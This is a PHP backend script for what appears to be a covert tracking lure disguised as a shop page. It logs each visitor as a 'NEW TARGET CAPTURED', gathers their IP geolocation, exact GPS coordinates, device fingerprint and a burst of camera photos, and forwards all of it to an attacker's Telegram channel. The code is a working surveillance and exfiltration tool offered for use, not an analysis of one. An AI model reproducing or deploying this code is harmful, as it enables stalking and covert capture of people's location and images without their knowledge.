<?php
require __DIR__.'/config.php';
header('Content-Type: application/json');

$in   = json_decode(file_get_contents('php://input'), true) ?: [];
$ip   = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$ip   = trim(explode(',', $ip)[0]);
$ua   = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';

/* ---- IP geo lookup (real, server-side, cannot be faked by client) ---- */
$geo = [];
$raw = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,lat,lon,timezone");
if($raw) $geo = json_decode($raw, true) ?: [];

/* ---- Build the big report ---- */
$t = date('Y-m-d H:i:s');
$m  = "<b>🎯 NEW TARGET CAPTURED</b>\n";
$m .= "<i>{$t}</i>\n";
$m .= "━━━━━━━━━━━━━━━━━━━━\n";
$m .= "<b>🌐 IP:</b> <code>{$ip}</code>\n";
$m .= "<b>🏢 ISP:</b> ".($geo['isp']     ?? '—')."\n";
$m .= "<b>📍 IP Loc:</b> ".($geo['city']  ?? '—').", ".($geo['regionName'] ?? '—').", ".($geo['country'] ?? '—')."\n";
$m .= "<b>🗺️ IP Coords:</b> ".($geo['lat'] ?? '—').", ".($geo['lon'] ?? '—')."\n";
$m .= "<b>🕒 TZ:</b> ".($geo['timezone'] ?? '—')."\n";
$m .= "━━━━━━━━━━━━━━━━━━━━\n";

if(!empty($in['lat'])){
    $m .= "<b>📡 GPS EXACT:</b> <code>{$in['lat']}, {$in['lng']}</code>\n";
    $m .= "<b>🎯 Accuracy:</b> ".round($in['acc'] ?? 0)."m\n";
    $m .= "<b>🔗 Map:</b> https://maps.google.com/?q={$in['lat']},{$in['lng']}\n";
} else {
    $m .= "<b>📡 GPS:</b> denied / unavailable\n";
}

$m .= "━━━━━━━━━━━━━━━━━━━━\n";
$m .= "<b>💻 Platform:</b> ".($in['platform'] ?? '—')."\n";
$m .= "<b>🖥️ Screen:</b> ".($in['screen'] ?? '—')."\n";
$m .= "<b>🌍 Lang:</b> ".($in['lang'] ?? '—')."\n";
$m .= "<b>🔋 Battery:</b> ".($in['battery'] ?? '—')."\n";
$m .= "<b>📶 Conn:</b> ".($in['conn'] ?? '—')."\n";
$m .= "<b>👆 Touch:</b> ".($in['touch'] ? 'yes' : 'no')."\n";
$m .= "<b>🧠 Cores:</b> ".($in['cores'] ?? '—')."\n";
$m .= "<b>🗂️ UA:</b>\n<code>".htmlspecialchars(substr($ua,0,300))."</code>";

tg($m);

/* ---- Camera photo burst ---- */
if(!empty($in['photos']) && is_array($in['photos'])){
    $i = 1;
    foreach($in['photos'] as $dataUrl){
        $b64 = preg_replace('#^data:image/\w+;base64,#', '', $dataUrl);
        $bin = base64_decode($b64);
        if(!$bin) continue;
        $tmp = tempnam(sys_get_temp_dir(), 'cam');
        file_put_contents($tmp, $bin);
        tgPhoto($tmp, "📸 {$SHOP_NAME} — frame {$i}");
        @unlink($tmp);
        $i++;
    }
}

echo json_encode(['ok' => true]);
